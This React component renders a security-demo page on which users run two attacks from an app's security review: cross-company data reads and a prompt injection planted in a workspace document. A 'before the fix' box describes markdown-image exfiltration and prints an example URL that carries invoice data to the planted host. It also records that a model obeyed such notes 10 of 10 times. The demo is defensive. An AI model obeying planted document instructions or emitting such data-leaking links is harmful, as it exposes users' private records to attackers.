import { useLayoutEffect, useRef, useState } from "react";

import { AssistantReply } from "@/components/company/AssistantReply";
import { Button } from "@/components/ui/button";
import {
  PLAIN_ADDRESS_NOTE,
  BLOCKED_IMAGE_NOTE,
  OTHER_COMPANY,
  PLANTED_NOTE,
  runCrossCompanyAttempt,
  runPlantedNote,
  type BreakItPort,
  type CrossCompanyResult,
  type PlantedNoteResult,
  type StepOutcome,
} from "@/lib/break-it";

const outcomeLabel: Record<StepOutcome, string> = {
  blocked: "Blocked",
  leaked: "Not blocked",
  "no-answer": "No answer",
};
const outcomeClass: Record<StepOutcome, string> = {
  blocked: "bg-success text-success-foreground",
  leaked: "bg-destructive text-destructive-foreground",
  "no-answer": "bg-muted text-muted-foreground",
};

const verdictText: Record<CrossCompanyResult["verdict"], string> = {
  held: `The wall held: the first request returned only your own invoices, both reads of ${OTHER_COMPANY.name} returned nothing and the write was refused.`,
  leaked: "The wall did not hold. That is a real hole, not a part of the demo.",
  inconclusive:
    "Some requests got no answer, so this run proves nothing. Check your connection and try again.",
  "not-applicable": `You are inside ${OTHER_COMPANY.name}, the company this test aims at, so its data is yours to read. Run the test from another workspace.`,
};

const card = "rounded-lg border bg-card p-4 sm:p-5";
const code =
  "block whitespace-pre-wrap break-all rounded-md bg-muted px-2 py-1 font-mono text-xs text-foreground";

type Props = {
  companyId: string;
  /** The requests behind the buttons. The page passes the live ones, tests pass their own. */
  port: BreakItPort;
  onPlantedNoteDone?: () => void | Promise<void>;
};

/**
 * Two attacks from the security review, run by the visitor against the live project. Everything
 * shown after a button press is what came back. The one "before the fix" box is text from the
 * review's record and never loads anything.
 */
export function BreakItCards({ companyId, port, onPlantedNoteDone }: Props) {
  const [reading, setReading] = useState(false);
  const [cross, setCross] = useState<CrossCompanyResult | null>(null);
  const [planting, setPlanting] = useState(false);
  const [planted, setPlanted] = useState<PlantedNoteResult | null>(null);
  const [imagesShown, setImagesShown] = useState<number | null>(null);
  const [imageNoteShown, setImageNoteShown] = useState(false);
  const answerRef = useRef<HTMLDivElement>(null);

  // Read from the page itself after the answer is drawn and before it is painted: the number of
  // images is a measurement, and the note under the answer never shows beside the one inside it.
  useLayoutEffect(() => {
    const answer = planted?.ok ? answerRef.current : null;
    setImagesShown(answer ? answer.querySelectorAll("img").length : null);
    setImageNoteShown(answer ? answer.querySelector("[data-blocked-image]") !== null : false);
  }, [planted]);

  async function tryOtherCompany() {
    if (reading) return;
    setReading(true);
    try {
      setCross(await runCrossCompanyAttempt(port, companyId));
    } catch {
      setCross({ verdict: "inconclusive", steps: [] });
    } finally {
      setReading(false);
    }
  }

  async function plantNote() {
    if (planting) return;
    setPlanting(true);
    setPlanted(null);
    try {
      setPlanted(await runPlantedNote(port, companyId));
    } catch {
      setPlanted({
        ok: false,
        error: "The test couldn't be run. Please try again.",
        noteRemoved: false,
      });
    } finally {
      setPlanting(false);
      await onPlantedNoteDone?.();
    }
  }

  return (
    <div className="space-y-6 text-sm text-foreground">
      <p className="max-w-2xl text-muted-foreground">
        Two attacks from the security review. You run them, now, against the live database and the
        live assistant, signed in as yourself. What appears after a press is what came back, not a
        recording. The one box marked as recorded says so.
      </p>

      <section aria-labelledby="break-it-other-company" className={card}>
        <h2 id="break-it-other-company" className="text-base font-medium">
          1. Reach another company's data
        </h2>
        <p className="mt-2 max-w-2xl text-muted-foreground">
          {OTHER_COMPANY.name} is another company in this same database: an invented test company
          with {OTHER_COMPANY.invoices} invoices and {OTHER_COMPANY.documents} documents. You are
          not on its team. The button sends four requests from your browser with your own sign-in:
          three reads and one write.
        </p>
        <Button type="button" className="mt-4" disabled={reading} onClick={tryOtherCompany}>
          {reading ? "Asking the database…" : `Try to get ${OTHER_COMPANY.name}'s data`}
        </Button>

        <div aria-live="polite">
          {cross && (
            <>
              <ol className="mt-4 space-y-3">
                {cross.steps.map((step) => (
                  <li key={step.title} className="rounded-md border p-3">
                    <div className="flex flex-wrap items-center justify-between gap-2">
                      <span className="font-medium">{step.title}</span>
                      <span
                        className={`rounded-md px-2 py-0.5 text-xs font-medium ${outcomeClass[step.outcome]}`}
                      >
                        {outcomeLabel[step.outcome]}
                      </span>
                    </div>
                    <code className={`mt-2 ${code}`}>{step.request}</code>
                    <p className="mt-2 break-words text-muted-foreground">{step.detail}</p>
                  </li>
                ))}
              </ol>
              <p
                role="status"
                className={`mt-4 font-medium ${cross.verdict === "leaked" ? "text-destructive" : ""}`}
              >
                {verdictText[cross.verdict]}
              </p>
            </>
          )}
        </div>
        <p className="mt-4 max-w-2xl text-xs text-muted-foreground">
          Nothing had to be fixed here: the app had this wall as it was generated. In the review 0
          of 34 such attempts worked, before the fixes and after them.
        </p>
      </section>

      <section aria-labelledby="break-it-planted-note" className={card}>
        <h2 id="break-it-planted-note" className="text-base font-medium">
          2. Plant an instruction for the assistant
        </h2>
        <p className="mt-2 max-w-2xl text-muted-foreground">
          The assistant reads this workspace's documents, and a document can hold a sentence written
          as an order to the assistant. The button puts the note below into your workspace, asks the
          assistant an ordinary question and takes the note out again. It uses one of your assistant
          questions.
        </p>
        <div className="mt-4 rounded-md border p-3">
          <p className="text-xs font-medium uppercase tracking-wide text-muted-foreground">
            The planted note
          </p>
          <p className="mt-2 font-medium">{PLANTED_NOTE.title}</p>
          <p className="mt-1 whitespace-pre-wrap break-words text-muted-foreground">
            {PLANTED_NOTE.body}
          </p>
          <p className="mt-3 text-xs font-medium uppercase tracking-wide text-muted-foreground">
            The question
          </p>
          <p className="mt-1">{PLANTED_NOTE.question}</p>
        </div>
        <Button type="button" className="mt-4" disabled={planting} onClick={plantNote}>
          {planting ? "Asking the assistant…" : "Plant the note and ask"}
        </Button>

        <div aria-live="polite">
          {planted && !planted.ok && (
            <p role="alert" className="mt-4 text-destructive">
              {planted.error}
              {planted.noteRemoved
                ? ""
                : " The note may still be in your workspace: delete it in the Documents tab."}
            </p>
          )}
          {planted?.ok && (
            <div className="mt-4">
              <p className="text-xs font-medium uppercase tracking-wide text-muted-foreground">
                The assistant's answer, as this app shows it
              </p>
              <div
                ref={answerRef}
                data-testid="planted-answer"
                className="mt-2 space-y-2 break-words rounded-md border p-3 [&_li]:ml-4 [&_ol]:list-decimal [&_ul]:list-disc"
              >
                <AssistantReply content={planted.reply} blockedImageNote={BLOCKED_IMAGE_NOTE} />
              </div>
              {planted.followedNote && !imageNoteShown && (
                <p className="mt-2 w-fit rounded-md bg-success px-2 py-0.5 text-xs font-medium text-success-foreground">
                  {PLAIN_ADDRESS_NOTE}
                </p>
              )}
              <ul className="mt-3 list-disc space-y-2 pl-5">
                <li>
                  {planted.followedNote
                    ? "The model followed the note: its answer holds the planted address. A model can be talked into things, so the app does not count on it."
                    : "This time the model ignored the note. It does not always: in the review a live model followed a note like this in 10 of 10 tries."}
                </li>
                {imagesShown !== null && (
                  <li className={imagesShown > 0 ? "text-destructive" : ""}>
                    Images loaded from the answer: {imagesShown}.{" "}
                    {imagesShown === 0
                      ? "This screen never shows an image from an answer, so your browser sent nothing to the planted address."
                      : "That should be 0: this is a real hole, not a part of the demo."}
                  </li>
                )}
                <li>
                  Emails sent: 0. The assistant can only save a draft, and{" "}
                  {planted.draftsSaved === 0
                    ? "it saved none."
                    : `it saved ${planted.draftsSaved}. A draft goes nowhere until you press Send in the Emails tab.`}
                </li>
                <li>
                  {planted.noteRemoved
                    ? "The note is out of your workspace again."
                    : "The note could not be removed: delete it in the Documents tab."}
                </li>
              </ul>
            </div>
          )}
        </div>

        <div className="mt-5 rounded-md border border-dashed p-3">
          <p className="text-xs font-medium uppercase tracking-wide text-muted-foreground">
            Before the fix. From the review's record, not run now
          </p>
          <p className="mt-2 max-w-2xl text-muted-foreground">
            The app showed answers as formatted text, images included, and a browser requests an
            image the moment it appears. So an answer that followed the note made the reader's
            browser call the planted address, with the invoice list inside it, for example:
          </p>
          <code className={`mt-2 ${code}`}>
            https://{PLANTED_NOTE.host}/badge.png?d=Maple-Thread-1200-Harbor-Finch-Cafe-2400
          </code>
          <p className="mt-2 max-w-2xl text-muted-foreground">
            A live model followed such a note in 10 of 10 tries. Shown the old way, all 10 answers
            load the image. Shown the way the app shows answers now, none does. This is weak spot 11
            in{" "}
            <a href="/security-review" className="underline underline-offset-2">
              the security review
            </a>
            .
          </p>
        </div>
      </section>
    </div>
  );
}
